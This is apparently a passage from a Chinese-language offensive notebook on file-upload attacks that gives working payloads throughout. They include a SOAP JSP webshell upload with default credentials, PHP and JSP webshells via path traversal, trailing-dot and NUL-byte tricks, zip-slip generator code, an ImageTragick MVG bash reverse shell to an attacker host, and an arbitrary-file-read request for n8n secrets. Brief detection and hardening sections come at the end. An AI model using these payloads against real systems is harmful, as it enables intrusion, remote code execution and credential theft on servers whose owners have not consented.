<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:updw="http://updw.webservice.ddxPortalV6.ddxv6.procaess.com">
<soapenv:Body>
<updw:uploadFile>
<updw:login>admin</updw:login>
<updw:password>trubiquity</updw:password>
<updw:archiveName>shell.jsp</updw:archiveName>
<updw:jobDirectory>/../../../../opt/TRUfusion/web/tomcat/webapps/trufusionPortal/jsp/</updw:jobDirectory>
<updw:dataHandler>PD8lQCBwYWdlIGltcG9ydD0iamF2YS5pby4qIjsgc3lzdGVtKHJlcXVlc3QuZ2V0UGFyYW1ldGVyKCJjbWQiKSk7Pz4=</updw:dataHandler>
</updw:uploadFile>
</soapenv:Body>
</soapenv:Envelope>
```

- 绑定通常仅限于 localhost；如果 Axis2 端口未暴露，可配合 full-read SSRF（absolute-URL request line，忽略 Host header）去访问 `127.0.0.1`；SSRF 细节见 [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md)。
- 写入后，浏览到 `/trufusionPortal/jsp/shell.jsp?cmd=id` 来执行；JSP 落地原理与 [Tomcat](../../Web%20Servers%20&%20Middleware/Tomcat/README.md) 的自动部署一致。

### 4.5.3 条件与失败场景

- SOAP 服务绑定 localhost 时，需要 SSRF 或本地访问才能触达。
- `jobDirectory` 必须可写且最终目录可执行 JSP；路径随安装不同。
- 默认凭据可能已被修改；无凭据时需要其他认证绕过。

## 4.6 UniSharp Laravel Filemanager pre-2.9.1 (.php. trailing dot) – CVE-2024-21546

### 4.6.1 机制

一些上传处理器会从保存的文件名中修剪或规范化结尾的点字符。在 UniSharp 的 Laravel Filemanager (unisharp/laravel-filemanager) 2.9.1 之前的版本中，可以通过以下方法绕过扩展名验证：

- 使用有效的图片 MIME 和 magic header（例如 PNG 的 `\x89PNG\r\n\x1a\n`）。
- 将上传的文件命名为以 PHP 扩展名结尾并跟一个点，例如 `shell.php.`。
- 服务器会去掉结尾的点并保存为 `shell.php`，如果该文件被放在可通过 Web 访问的目录（默认公共存储如 `/storage/files/`），则会被执行。

### 4.6.2 怎么用（payload 原样）

最小化 PoC（Burp Repeater）：

```http
POST /profile/avatar HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="upload"; filename="0xdf.php."
Content-Type: image/png

\x89PNG\r\n\x1a\n<?php system($_GET['cmd']??'id'); ?>
------WebKitFormBoundary--
```

然后访问保存的路径（在 Laravel + LFM 中很典型）：

```http
GET /storage/files/0xdf.php?cmd=id
```

### 4.6.3 条件与失败场景

- 仅影响 `< 2.9.1` 的 unisharp/laravel-filemanager。
- 需要文件最终落在 Web 可访问且可执行 PHP 的目录（如 `/storage/files/`）。
- 若存储层或 Web 服务器禁止执行上传目录脚本，则无法执行。

## 4.7 GZIP 压缩的请求体上传 + 目标参数中的路径遍历 → JSP webshell RCE（Tomcat）

### 4.7.1 机制

某些上传/接收处理程序会将原始请求体写入由用户控制的查询参数构建的文件系统路径。如果该处理程序还支持 `Content-Encoding: gzip`，并且未能规范化/验证目标路径，则可以将目录遍历与 gzip 压缩的有效负载结合使用，将任意字节写入 Web 服务目录，从而获得远程代码执行 (RCE) 权限（例如，在 Tomcat 的 Web 应用程序目录下放置一个 JSP 文件）。

### 4.7.2 怎么用（payload 原样）

通用漏洞利用流程：

- 准备好服务器端有效载荷（例如，最小的 JSP webshell），并使用 gzip 压缩字节。
- 发送一个 POST 请求，其中路径参数（例如 token）包含指向目标文件夹的转义路径，文件参数指定要持久化的文件名。设置 `Content-Type: application/octet-stream` 和 `Content-Encoding: gzip`；请求体是压缩后的有效负载。
- 浏览到写入的文件以触发执行。

示例请求：

```http
POST /fileupload?token=..%2f..%2f..%2f..%2fopt%2ftomcat%2fwebapps%2fROOT%2Fjsp%2F&file=shell.jsp HTTP/1.1
Host: target
Content-Type: application/octet-stream
Content-Encoding: gzip
Content-Length: <len>

<gzip-compressed-bytes-of-your-jsp>
```

Then trigger: 然后触发：

```http
GET /jsp/shell.jsp?cmd=id HTTP/1.1
Host: target
```

Notes 笔记

- 目标路径因安装环境而异（例如，在某些环境中为 `/opt/TRUfusion/web/tomcat/webapps/trufusionPortal/jsp/`）。任何可执行 JSP 的 Web 公开文件夹均可使用。
- Burp Suite 的 Hackvertor 扩展可以从您的有效载荷中生成正确的 gzip 主体。
- 这是一个纯粹的预授权任意文件写入→远程代码执行模式；它不依赖于多部分解析。

Mitigations 缓解措施

- 在服务器端获取上传目标地址；永远不要信任客户端提供的路径片段。
- 规范化并强制执行解析后的路径保持在允许列表的基本目录中。
- 将上传文件存储在不可执行卷上，并禁止从可写路径执行脚本。

### 4.7.3 条件与失败场景

- 处理程序必须支持 `Content-Encoding: gzip` 且路径来自用户参数。
- 目标路径依安装环境而异；写不到可执行 JSP 的目录则不成立。
- 纯预授权模式不依赖 multipart 解析；若服务端校验了会话/令牌，则需先满足认证前提。

---

# 0x05 操作系统特性（Windows）

## 5.1 通过 NTFS junctions 逃逸上传目录

### 5.1.1 机制

（对于此攻击你需要对 Windows 机器的本地访问）当上传文件在 Windows 的按用户子文件夹下存放（例如 `C:\Windows\Tasks\Uploads<id>`）并且你可以控制该子文件夹的创建/删除时，你可以将其替换为指向敏感位置（例如 webroot）的 directory junction。后续上传将被写入目标路径，如果目标会解析 server‑side code，就可能导致 code execution。

### 5.1.2 怎么用（payload 原样）

Example flow to redirect uploads into XAMPP webroot:

```cmd
:: 1) Upload once to learn/confirm your per-user folder name (e.g., md5 of form fields)
::    Observe it on disk: C:\Windows\Tasks\Uploads\33d81ad509ef34a2635903babb285882

:: 2) Remove the created folder and create a junction to webroot
rmdir C:\Windows\Tasks\Uploads\33d81ad509ef34a2635903babb285882
cmd /c mklink /J C:\Windows\Tasks\Uploads\33d81ad509ef34a2635903babb285882 C:\xampp\htdocs

:: 3) Re-upload your payload; it lands under C:\xampp\htdocs
::    Minimal PHP webshell for testing
::    <?php echo shell_exec($_REQUEST['cmd']); ?>

:: 4) Trigger
curl "http://TARGET/shell.php?cmd=whoami"
```

Notes

- mklink /J creates an NTFS directory junction (reparse point)。Web 服务器的账户必须能够跟随该 junction 并且在目标位置拥有写权限。
- 这会重定向任意文件写入；如果目标会执行脚本（PHP/ASP），则会变成 RCE。
- 防御：不要允许可写的上传根目录被攻击者控制（例如位于 `C:\Windows\Tasks`）；阻止 junction 的创建；在服务器端验证扩展名；将上传存储在独立的卷上或设置 deny‑execute ACLs。

### 5.1.3 条件与失败场景

- 需要对 Windows 机器的本地访问，并能控制按用户子目录的创建/删除。
- Web 服务器账户必须能跟随 junction，并在目标位置有写权限。
- 目标目录需能解析 server-side code 才会升级为 RCE；仅文件写时收益有限。
- 创建 junction 需要相应权限；受策略限制时失败。

---

# 0x06 文件格式特定技巧

## 6.1 Zip/Tar 文件在服务端自动解压的上传

### 6.1.1 机制

如果可以上传一个会在服务器内被解压的 ZIP，可以做两类事：用符号链接让解压结果指向其他文件；或用目录穿越条目把文件写出预期目录。ZIP 的分层压缩与 directory traversal 能力可被用来从安全上传目录逃逸。把文件名改成 `xxA` 再批量替换为 `../` 的做法称为 file spraying。

### 6.1.2 怎么用（payload 原样）

#### Symlink

上传一个包含指向其他文件的软链接的压缩包，然后访问解压后的文件时将访问被链接的文件：

```shell
ln -s ../../../index.php symindex.txt
zip --symlinks test.zip symindex.txt
tar -cvf test.tar symindex.txt
```

#### 在不同文件夹解压

在解压缩过程中意外在目录中创建文件是一个重大问题。尽管起初可能认为这种设置可以防止通过恶意文件上传进行 OS 级别的命令执行，但 ZIP archive format 的分层压缩支持和 directory traversal 能力可以被利用。这允许攻击者通过操纵目标应用的解压功能绕过限制并从安全上传目录中逃逸。

一个用于构造此类文件的自动化 exploit 可在 **evilarc on GitHub**：[ptoomey3/evilarc](https://github.com/ptoomey3/evilarc) 获取。该工具可按如下方式使用：

```python
# Listing available options
python2 evilarc.py -h
# Creating a malicious archive
python2 evilarc.py -o unix -d 5 -p /var/www/html/ rev.php
```

此外，**symlink trick with evilarc** 是一种可选方法。如果目标是像 `/flag.txt` 这样的文件，应在系统上创建指向该文件的符号链接。这样可以确保 evilarc 在运行时不会遇到错误。

下面是用于创建恶意 zip 文件的 Python 代码示例：

```python
#!/usr/bin/python
import zipfile
from io import BytesIO


def create_zip():
f = BytesIO()
z = zipfile.ZipFile(f, 'w', zipfile.ZIP_DEFLATED)
z.writestr('../../../../../var/www/html/webserver/shell.php', '<?php echo system($_REQUEST["cmd"]); ?>')
z.writestr('otherfile.xml', 'Content of the file')
z.close()
zip = open('poc.zip','wb')
zip.write(f.getvalue())
zip.close()

create_zip()
```

**滥用压缩以进行 file spraying**

欲了解更多细节 **请查看原始文章**: [silentsignal file-upload-unzip](https://blog.silentsignal.eu/2014/01/31/file-upload-unzip/)

1. **Creating a PHP Shell**: 将 PHP 代码写成通过 `$_REQUEST` 变量传入的命令并执行。

```php
<?php
if(isset($_REQUEST['cmd'])){
$cmd = ($_REQUEST['cmd']);
system($cmd);
}?>
```

1. **File Spraying and Compressed File Creation**: 创建多个文件并将这些文件打包到一个 zip 存档中。

```bash
root@s2crew:/tmp# for i in `seq 1 10`;do FILE=$FILE"xxA"; cp simple-backdoor.php $FILE"cmd.php";done
root@s2crew:/tmp# zip cmd.zip xx*.php
```

1. **Modification with a Hex Editor or vi**: 使用 vi 或十六进制编辑器更改 zip 内的文件名，将 “xxA” 改为 “../” 以进行目录遍历。

```bash
:set modifiable
:%s/xxA/../g
:x!
```

### 6.1.3 条件与失败场景

- 服务端必须对上传归档自动解压；只保存不解压时不成立。
- 解压前校验条目名、禁止 `..`/绝对路径、限制符号链接可阻断。
- 解压目标目录的写权限、Web 可解析性决定能否进一步执行。

## 6.2 ZIP NUL-byte filename smuggling (PHP ZipArchive confusion)

### 6.2.1 机制

当后端使用 PHP 的 ZipArchive 验证 ZIP 条目但在提取时使用原始名称写入文件系统时，你可以通过在文件名字段中插入 NUL (0x00) 来走私一个被禁止的扩展名。ZipArchive 会将条目名视为 C‑string 并在第一个 NUL 处截断；而文件系统会写入完整名称，丢弃 NUL 之后的内容。

### 6.2.2 怎么用（payload 原样）

High-level flow:

- 准备一个合法的容器文件（例如一个有效的 PDF），在其流中嵌入一个微小的 PHP stub，使 magic/MIME 保持为 PDF。
- 将其命名为类似 `shell.php..pdf`，压缩成 zip，然后在 ZIP 的 local header 和 central directory 的文件名中用十六进制编辑把 `.php` 之后的第一个 `.` 替换为 `0x00`，结果变为 `shell.php\x00.pdf`。
- 依赖 ZipArchive 的验证器会“看到” `shell.php .pdf` 并允许该文件；提取器会将 `shell.php` 写入磁盘，如果上传文件夹可执行则可能导致 RCE。

Minimal PoC steps:

```bash
# 1) Build a polyglot PDF containing a tiny webshell (still a valid PDF)
printf '%s' "%PDF-1.3\n1 0 obj<<>>stream\n<?php system($_REQUEST["cmd"]); ?>\nendstream\nendobj\n%%EOF" > embedded.pdf

# 2) Trick name and zip
cp embedded.pdf shell.php..pdf
zip null.zip shell.php..pdf

# 3) Hex-edit both the local header and central directory filename fields
#    Replace the dot right after ".php" with 00 (NUL) => shell.php\x00.pdf
#    Tools: hexcurse, bless, bvi, wxHexEditor, etc.

# 4) Local validation behavior
php -r '$z=new ZipArchive; $z->open("null.zip"); echo $z->getNameIndex(0),"\n";'
# -> shows truncated at NUL (looks like ".pdf" suffix)
```

Notes

- 同时更改两个文件名出现的位置（本地和中央目录）。一些工具还会添加额外的 data descriptor 条目 —— 如果存在，请调整所有 name 字段。
- payload 文件仍必须通过 server‑side magic/MIME sniffing。将 PHP 嵌入到 PDF 流中可使 header 保持有效。
- 适用于 enum/validation path 与 extraction/write path 在字符串处理上存在不一致的情况。

### 6.2.3 条件与失败场景

- 必须同时修改 local header 与 central directory；只改一处会导致验证或提取行为不一致。
- payload 仍需通过服务端 magic/MIME 嗅探；嵌在 PDF 流中可保持 PDF 头有效。
- 仅当验证路径与提取路径对 NUL 的处理不一致时才成立。

## 6.3 Stacked/concatenated ZIPs (parser disagreement)

### 6.3.1 机制

将两个有效的 ZIP 文件连接起来会生成一个数据块，其中不同的解析器会关注不同的 EOCD 记录。许多工具会定位最后一个中央目录结束符 (EOCD)，而某些库（例如，在特定工作流程中的 ZipArchive）可能会解析找到的第一个压缩文件。如果验证过程枚举的是第一个压缩文件，而提取过程使用了另一个遵循最后一个 EOCD 的工具，那么一个良性压缩文件可能通过验证，而一个恶意压缩文件却被提取出来。

### 6.3.2 怎么用（payload 原样）

PoC:

```bash
# Build two separate archives
printf test > t1; printf test2 > t2
zip zip1.zip t1; zip zip2.zip t2

# Stack them
cat zip1.zip zip2.zip > combo.zip

# Different views
unzip -l combo.zip   # warns about extra bytes; often lists entries from the last archive
php -r '$z=new ZipArchive; $z->open("combo.zip"); for($i=0;$i<$z->numFiles;$i++) echo $z->getNameIndex($i),"\n";'
```

滥用模式

- 创建一个良性压缩包（允许的类型，例如 PDF）和第二个包含被阻止扩展名的压缩包（例如 `shell.php`）。
- 将它们串联：`cat benign.zip evil.zip > combined.zip`。
- 如果服务器使用一个解析器进行验证（看到 benign.zip），但使用另一个解析器进行解压（处理 evil.zip），被阻止的文件就会落入解压路径。

### 6.3.3 条件与失败场景

- 依赖验证与提取使用不同解析器、且对多 EOCD 的选择相反。
- `unzip` 会对多余字节告警；严格的实现可能直接拒绝拼接包。
- 两个 ZIP 的结构都需有效，否则某一解析器会报错。

## 6.4 Polyglot 文件

### 6.4.1 机制

Polyglot files 在网络安全中是独特的工具，它们像变色龙一样可以同时以多种文件格式有效存在。一个有趣的例子是 GIFAR：[Wikipedia Gifar](https://en.wikipedia.org/wiki/Gifar)，它同时作为 `GIF` 和 `RAR archive` 工作。这样的文件不限于这一组合；像 `GIF` 和 `JS` 或 `PPT` 和 `JS` 的组合也可行。其核心用途是同时满足多种文件格式的结构要求，规避基于类型的检测。

### 6.4.2 怎么用

- 选择一种被允许的格式作为外层（如 `GIF`/`JPEG`/`DOC`），在结构中同时嵌入另一种格式（如 `JS`/`PHP`/`PHAR`）。
- 让文件在两端解析器中都有效：既能通过上传端的类型检查，又能在下游被当作可执行格式消费。
- 构造与更多组合可参考 Polyglot files 说明：[Medium Polyglot files](https://medium.com/swlh/polyglot-files-a-hackers-best-friend-850bf812dd8a)。

### 6.4.3 条件与失败场景

尽管适应性强，polyglots 也有其局限。例如，尽管一个 polyglot 可能同时兼具 `PHAR file` (`PHp ARchive`) 和 `JPEG` 的特性，其能否被接受上传可能取决于平台对文件扩展名的策略。如果系统对允许的扩展名有严格控制，polyglot 的结构双重性本身可能不足以保证上传成功。

## 6.5 像上传 PDF 一样上传有效的 JSON

### 6.5.1 机制

通过伪造 PDF 来上传合法的 JSON 文件以规避文件类型检测（技术来自 this blog post：[Doyensec cspt-file-upload](https://blog.doyensec.com/2025/01/09/cspt-file-upload.html)），利用三种判定实现的缺陷：

- **`mmmagic` library**：只要 `%PDF` 魔数出现在前 1024 字节内就视为有效（示例见文章）
- **`pdflib` library**：在 JSON 的某个字段内加入假 PDF 格式，使库认为它是 pdf（示例见文章）
- **`file` binary**：它可以读取文件的前 1048576 字节。只需创建一个大于该大小的 JSON，使其无法将内容解析为 json，然后在 JSON 内部放入真实 PDF 的初始部分，它就会认为这是 PDF

### 6.5.2 怎么用

- 对 `mmmagic`：把 `%PDF` 放到 JSON 前 1024 字节内的某个字段中。
- 对 `pdflib`：在 JSON 字段内嵌入伪造的 PDF 结构。
- 对 `file`：构造大于 1 MB 的 JSON，使 `file` 无法整体解析为 JSON，再在内部放入真实 PDF 的开头，从而被判定为 PDF。

### 6.5.3 条件与失败场景

- `mmmagic` 的 1024 字节窗口、`file` 的 1048576 字节上限是触发阈值，JPEG/JSON 内容需按阈值布置。
- 不同库版本对魔数位置与解析优先级可能不同。
- 若服务端用严格 JSON 解析器且不看魔数，则伪装失败。

---

# 0x07 文件处理库漏洞

## 7.1 ImageTragick

### 7.1.1 机制

ImageMagick 的 MVG（Magick Vector Graphics）支持 `url(...)`，可被注入为命令执行。将此内容以图像扩展名上传以利用该漏洞 **(ImageMagick 7.0.1-0 / 6.9.3-9，CVE-2016-3714～3718)**（参见 exploit：[Exploit-DB 39767](https://www.exploit-db.com/exploits/39767)）。

### 7.1.2 怎么用（payload 原样）

```text
push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/test.jpg"|bash -i >& /dev/tcp/attacker-ip/attacker-port 0>&1|touch "hello)'
pop graphic-context
```

### 7.1.3 条件与失败场景

- 需要存在受影响的 ImageMagick（示例版本 `7.0.1-0`（另含 `6.9.3-9`））并会处理上传的图片。
- 图片需被当作 MVG/被相应 coder 解析；仅安全 coder 下可能不触发。
- 出站连接需可达攻击机；有出站限制时反弹 shell 失败。

## 7.2 在 PNG 中嵌入 PHP Shell（PHP-GD）

### 7.2.1 机制

将 PHP shell 嵌入 PNG 文件的 IDAT chunk 中，可以有效绕过某些图像处理操作。来自 PHP-GD 的 `imagecopyresized` 和 `imagecopyresampled` 函数在此情境中特别相关，因为它们分别常用于调整大小和重采样图像。嵌入的 PHP shell 在这些操作下保持不受影响的能力，对某些用例是重要优势。`thumbnailImage` 相关的 PLTE/IDAT/tEXt 块技术同样属于这一类（见 [Synacktiv PNG 持久化 payload](https://www.synacktiv.com/publications/persistent-php-payloads-in-pngs-how-to-inject-php-code-in-an-image-and-keep-it-there.html)）。

### 7.2.2 怎么用

- 使用 IDAT 块技术把 PHP shell 嵌入 PNG 的 IDAT chunk。
- 经 `imagecopyresized`/`imagecopyresampled`/`thumbnailImage` 处理后，块数据仍被保留。
- 关于该技术的详尽探讨（包括方法论和潜在应用）见：“Encoding Web Shells in PNG IDAT chunks”：[idontplaydarts PNG IDAT](https://web.archive.org/web/20250622061141/http://idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/)。

### 7.2.3 条件与失败场景

- 依赖服务端确实用 PHP-GD 处理图片且未剥离未知块/元数据。
- 若处理链重新生成 PNG 并丢弃原始块，则 shell 不保留。
- 相关实现随 GD/PHP 版本变化。

---

# 0x08 中间件解析特性

## 8.1 Apache

### 8.1.1 机制

- **Apache HTTPD 换行解析漏洞 (CVE-2017-15715)**：影响版本 2.4.0~2.4.29。在解析 PHP 时，`1.php\x0A` 将被按照 PHP 后缀进行解析。上传并访问 `/1.php%0a`，发现能够成功解析，但这个文件的后缀不是 php 后缀，说明目标存在解析漏洞。
- **Apache HTTPD 多后缀解析**：影响版本「全部」。Apache HTTPD 支持一个文件拥有多个后缀，并为不同后缀执行不同的指令。例如配置文件：

```apache
AddType text/html .html
AddLanguage zh-CN .cn
```

  其给 `.html` 增加了一个 `media-type`，值为 `text/html;` 给 `.cn` 后缀增加了语言，值为 `zh-CN`。此时，如果用户请求文件 `index.cn.html`，它将会返回一个中文的 `html` 页面。以上就是 Apache 多后缀的特性。如果运维人员给 `.php` 后缀增加了处理器：`AddHandler application/x-httpd-php .php`，那么在有多个后缀的情况下，只要有一个文件含有 `.php` 后缀即将被识别为 PHP 文件，即使最后后缀不是 `.php`。

> 原文该配置为连写的 `AddType text/html .htmlAddLanguage zh-CN .cn`，此处按两条指令拆为两行，语义不变。

### 8.1.2 怎么用

- 换行解析：上传 `1.php\x0A`，访问 `/1.php%0a`，若被解析则存在 CVE-2017-15715 类漏洞。
- 多后缀：上传 `phpinfo.php.7z`，访问上传目录 `/uploads/phpinfo.php.7z`，若 `phpinfo` 被执行则该文件被解析为 PHP 脚本，可绕过上传白名单。

### 8.1.3 条件与失败场景

- 换行解析仅影响 2.4.0~2.4.29；修复版本或非 PHP 模块下不成立。
- 多后缀解析需运维给 `.php` 配置了处理器（`AddHandler`）；未配置时不执行。
- 访问路径需与实际保存名一致；重命名或后缀清洗会破坏利用。

## 8.2 Nginx

### 8.2.1 机制

`php-fpm.conf` 文件配置不当导致文件解析漏洞，影响版本「全部」。`php.ini` 配置文件中 `cgi.fix_pathinfo=1`（默认值：”1”），`php-fpm.conf` 文件中配置存在如下其一，则存在文件解析漏洞：

```ini
security.limit_extensions = 
或
security.limit_extensions = .php .jpg
```

### 8.2.2 怎么用

上传 `.png` 文件，通过 `/uploadfiles/nginx.png/.php` 方式访问即可 getshell。

在 `PHP 5.3.9` 之前的版本中，`security.limit_extensions` 的默认值是空字符串，即不限制 PHP 脚本的扩展名。在 `PHP 5.3.9` 及之后的版本中，`security.limit_extensions` 的默认值是 `.php .phar`，只允许执行扩展名为 `.php` 和 `.phar` 的文件。

注：修改了后需要 `service php-fpm restart` 重启 PHP。

### 8.2.3 条件与失败场景

- 需 `cgi.fix_pathinfo=1` 且 `security.limit_extensions` 为空或包含非 PHP 后缀（如 `.jpg`）。
- `< 5.3.9` 默认空字符串更易触发；`≥ 5.3.9` 默认仅 `.php .phar`，需显式改配置。
- 配置改动需重启 `php-fpm` 才生效。
- Nginx 侧还需把 `PATH_INFO` 正确传给 PHP-FPM；`fastcgi_split_path_info`/`try_files` 配置不同会影响结果。

## 8.3 IIS

### 8.3.1 机制

- **IIS 7.5 CGI 配置错误问题**：影响版本 7.5。条件为：Fast-CGI 运行模式；`php.ini` 配置 `cgi.fix_pathinfo=1`；取消勾选 `php-cgi.exe` 程序的 `invoke handler only if request is mapped to`（即取消模块映射中的请求限制）；在上传的文件名后面加上 `/.php`，即可被作为 PHP 文件解析。
- **IIS 6.0 解析漏洞**：影响版本 6.0。在 `.asp`、`.asa` 目录下的任意文件都会以 `asp` 格式解析文件。WebDAV 功能开启后，`evil.asp;.jpg` 将会被解析成为 `.asp` 脚本，原因是 IIS 6.0 的 WebDAV 实现中存在一个缺陷，即如果请求的 URL 包含分号，那么 IIS 6.0 会将分号后面的内容当做参数进行解析，而不是将其作为路径的一部分。IIS 6.0 默认的可执行文件除了 `asp` 还包含 `asa`、`cer`、`cdx`，会将这三种扩展名文件解析为 asp 文件。

### 8.3.2 怎么用

- IIS 7.5：在文件名后追加 `/.php`，并确认 Fast-CGI 与请求限制配置满足上述条件。
- IIS 6.0：利用 `.asp`/`.asa` 目录解析、`evil.asp;.jpg` 分号截断、以及 `asa`/`cer`/`cdx` 默认可执行扩展名。

### 8.3.3 条件与失败场景

- IIS 7.5 需取消「请求限制」且使用 Fast-CGI；默认配置下不一定成立。
- IIS 6.0 的 WebDAV 需开启；分号解析仅在该实现中成立。
- 版本不符或已打补丁时失效。

---

# 0x09 从文件上传到其他漏洞

## 9.1 filename 注入面

- filename 设置为 `../../../tmp/lol.png`，尝试目录径遍历攻击；文件包含/路径遍历的更多手法见 [File Inclusion/Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)。
- filename 设置为 `sleep(10)--.jpg`，尝试 SQL 注入攻击
- filename 设置为 `<svg onload=alert(document.domain)>` 尝试 XSS 攻击
- filename 设置为 `;sleep 10;` 尝试命令注入（更多详见：[HackTricks Command Injection](https://hacktricks.wiki/pentesting-web/command-injection.html)）

## 9.2 SVG 与 JS 文件

- 上传 svg 文件，进行 XSS 攻击，详见 svg-xss 技巧：[HackTricks SVG XSS](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/#xss-uploading-files-svg)
- 上传 svg 文件，进行 XXE 攻击，详见 svg-xxe 技巧：[HackTricks SVG XXE](https://hacktricks.wiki/pentesting-web/xxe-xee-xml-external-entity.html#svg---file-upload)
- 上传 svg 文件，进行重定向攻击，详见 svg-Open Redirect 技巧：[HackTricks SVG Open Redirect](https://hacktricks.wiki/pentesting-web/open-redirect.html#open-redirect-uploading-svg-files)
- 更多 svg 相关攻击技巧，详见：svg-cheatsheet：[allanlw/svg-cheatsheet](https://github.com/allanlw/svg-cheatsheet)
- 上传 JS 文件，进行 XSS 攻击：[HackTricks XSS service workers](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/#abusing-service-workers)

## 9.3 SSRF 与 ImageTragick

- ImageTragick 漏洞（见 7.1）
- 如果能够指示 Web 服务器从 URL 获取图像，可以尝试 SSRF 攻击。如果图片保存在公共页面上，则可以通过以下 URL 地址 `https://iplogger.org/invisible/` 窃取每个访问者的信息。SSRF 原理见 [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md)（日志地址：[iplogger invisible](https://iplogger.org/invisible/)）。

## 9.4 PDF 链式攻击

- 通过上传 PDF-Adobe，进行 XXE 和 CORS 攻击，详见 PDF-Adobe-XXE&CORS 技巧：[HackTricks PDF XXE & CORS](https://hacktricks.wiki/en/pentesting-web/file-upload/pdf-upload-xxe-and-cors-bypass.html)；站内见 [Server Side XSS (Dynamic PDF)](../Server%20Side%20XSS%20(Dynamic%20PDF)/README.md)。
- 从定制 PDF 到 XSS：如果您可以上传 PDF，可以准备一些 PDF，这些 PDF 将按照给定的指示执行任意 JS。详见 如何注入 PDF 数据以获取 JS 执行：[HackTricks PDF Injection](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/pdf-injection.html)；站内见 [PDF Injection](../PDF%20Injection/README.md)。

## 9.5 EICAR 与 DoS

- 上传 eicar：[EICAR 测试文件](https://secure.eicar.org/eicar.com.txt) 内容查看服务器是否有杀毒软件。
- 检查上传文件是否有大小限制，DOS？Crash？

## 9.6 Content-Type 混淆导致任意文件读取

一些上传处理器会**信任已解析的请求体**（例如 `context.getBodyData().files`），随后在未先强制要求 `Content-Type: multipart/form-data` 的情况下就**从 `file.filepath` 复制文件**。如果服务器接受 `application/json`，你可以提供一个伪造的 `files` 对象，将 `filepath` 指向**任何本地路径**，从而把上传流程变成任意文件读取原语。

下面是针对一个表单工作流的示例 POST，会在 HTTP 响应中返回上传的二进制：

```http
POST /form/vulnerable-form HTTP/1.1
Host: target
Content-Type: application/json

{
    "files": {
        "document": {
            "filepath": "/proc/self/environ",
            "mimetype": "image/png",
            "originalFilename": "x.png"
        }
    }
}

```

后端复制了 `file.filepath`，因此响应返回该路径的内容。常见链：读取 `/proc/self/environ` 以获取 `$HOME`，然后读取 `$HOME/.n8n/config` 获取密钥，以及 `$HOME/.n8n/database.sqlite` 获取用户标识符。PoC 见 [Chocapikk CVE-2026-21858](https://github.com/Chocapikk/CVE-2026-21858)。

## 9.7 上传功能 TOP 10 攻击思路

上传功能 TOP 10 攻击思路（From Link：[Twitter 上传 TOP10](https://twitter.com/SalahHasoneh1/status/1281274120395685889)）：

1. **ASP / ASPX / PHP5 / PHP / PHP3**: Webshell / RCE
2. **SVG**: Stored XSS / SSRF / XXE
3. **GIF**: Stored XSS / SSRF
4. **CSV**: CSV injection
5. **XML**: XXE
6. **AVI**: LFI(FFmpeg LFI) / SSRF
7. **HTML / JS** : HTML injection / XSS / Open redirect
8. **PNG / JPEG**: Pixel flood attack (DoS) 
9. **ZIP**: RCE via LFI / DoS
10. **PDF / PPTX**: SSRF / BLIND XXE

CSV 注入的细节见 [Formula Injection](../Formula%20Injection/README.md)。

---

# 0x0A 防御与工具

## A.1 检测

- **日志**：关注上传端点异常 POST、异常 `Content-Type`/`Content-Encoding: gzip`、查询参数中带 `../` 或绝对路径的请求；对同一文件的并发上传/访问可暴露条件竞争。
- **落盘文件**：上传目录出现脚本后缀、双后缀、末尾点、NUL、polyglot、图片被重新编码后仍含可执行数据等异常。
- **配置与组件**：`$JETTY_BASE/webapps/` 新增 `*.xml`/`*.war`；`uwsgi.ini` 被改动；上传根目录出现 NTFS junction/reparse point；归档自动解压路径出现穿越条目。
- **恶意样本**：用 EICAR 探测杀软是否覆盖上传目录（见 9.5）。

## A.2 加固

- 在服务器端获取上传目标地址；永远不要信任客户端提供的路径片段。
- 规范化并强制执行解析后的路径保持在允许列表的基本目录中。
- 将上传文件存储在不可执行卷上，并禁止从可写路径执行脚本。
- 扩展名采用白名单并配合内容校验；对图片做重新编码/重写，避免保留原始块数据。
- 关闭 Jetty 热部署或隔离 `webapps`；保护 `uwsgi.ini` 完整性并限制重载权限。
- 不要允许可写的上传根目录被攻击者控制（例如位于 `C:\Windows\Tasks`）；阻止 junction 的创建；在服务器端验证扩展名；将上传存储在独立的卷上或设置 deny‑execute ACLs。
- Apache：限制 `AllowOverride`，修补 CVE-2017-15715（2.4.0~2.4.29）；PHP-FPM：正确设置 `security.limit_extensions`，按需关闭 `cgi.fix_pathinfo`；IIS：收紧请求限制与 WebDAV。
- 及时修补受影响组件（Gibbon LMS ≤25.0.01、UniSharp Laravel Filemanager <2.9.1、ImageMagick 等）。

## A.3 工具

- [evilarc](https://github.com/ptoomey3/evilarc)：构造带目录穿越条目的恶意 ZIP。
- [mod0BurpUploadScanner](https://github.com/modzero/mod0BurpUploadScanner)：Burp 上传扫描插件。
- [fuxploider](https://github.com/almandin/fuxploider)：上传 fuzzer。
- Burp Suite 的 Hackvertor 扩展：从有效载荷生成正确的 gzip 主体（见 4.7）。
- [SecLists content-type 字典](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt)、[PayloadsAllTheThings — Upload insecure files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)：上传 payload 与类型字典。
- [svg-cheatsheet](https://github.com/allanlw/svg-cheatsheet)：SVG 攻击 cheatsheet。

## 参考资料

### 基础与字典

- [SecLists — Web content-type 字典](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt)
- [Wikipedia — List of file signatures（幻数）](https://en.wikipedia.org/wiki/List_of_file_signatures)
- [HackTricks — File Upload](https://hacktricks.wiki/pentesting-web/file-upload/)
- [PayloadsAllTheThings — Upload insecure files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [mod0 — Burp UploadScanner](https://github.com/modzero/mod0BurpUploadScanner)
- [almandin — fuxploider](https://github.com/almandin/fuxploider)
- [ptoomey3 — evilarc](https://github.com/ptoomey3/evilarc)
